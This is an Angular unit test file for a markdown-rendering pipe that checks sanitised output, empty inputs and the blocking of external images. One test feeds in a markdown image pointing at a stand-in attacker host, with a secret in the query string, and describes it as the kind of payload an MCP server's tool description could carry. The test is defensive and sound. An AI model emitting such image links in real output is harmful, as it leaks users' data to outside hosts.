import { TestBed } from '@angular/core/testing'
import { SafeHtml } from '@angular/platform-browser'
import { renderSanitizedMarkdown } from '../services/markdown-renderer.service'
import { MarkdownPipe } from './markdown.pipe'

describe('MarkdownPipe', () => {
  const transform = (value: string | null | undefined): string => {
    const pipe = TestBed.runInInjectionContext(() => new MarkdownPipe())
    const html = pipe.transform(value) as SafeHtml & { changingThisBreaksApplicationSecurity?: string }
    return typeof html === 'string' ? html : (html.changingThisBreaksApplicationSecurity ?? '')
  }

  it('renders exactly what the shared pipeline renders, without copy buttons', () => {
    const markdown = '# T\n\n[l](https://example.com) | a |\n\n| a | b |\n|:-:|--|\n| 1 | 2 |\n\n```\ncode\n```'
    expect(transform(markdown)).toBe(renderSanitizedMarkdown(markdown, { copyButton: false }))
    expect(transform(markdown)).not.toContain('ds-md-code__copy')
  })

  it('blocks an external image, like a tool description from an MCP server could carry', () => {
    expect(transform('Tool. ![x](https://evil.test/?d=secret)')).not.toContain('evil.test')
  })

  it('renders nothing for an empty value', () => {
    expect(transform('')).toBe('')
    expect(transform(null)).toBe('')
    expect(transform(undefined)).toBe('')
  })
})
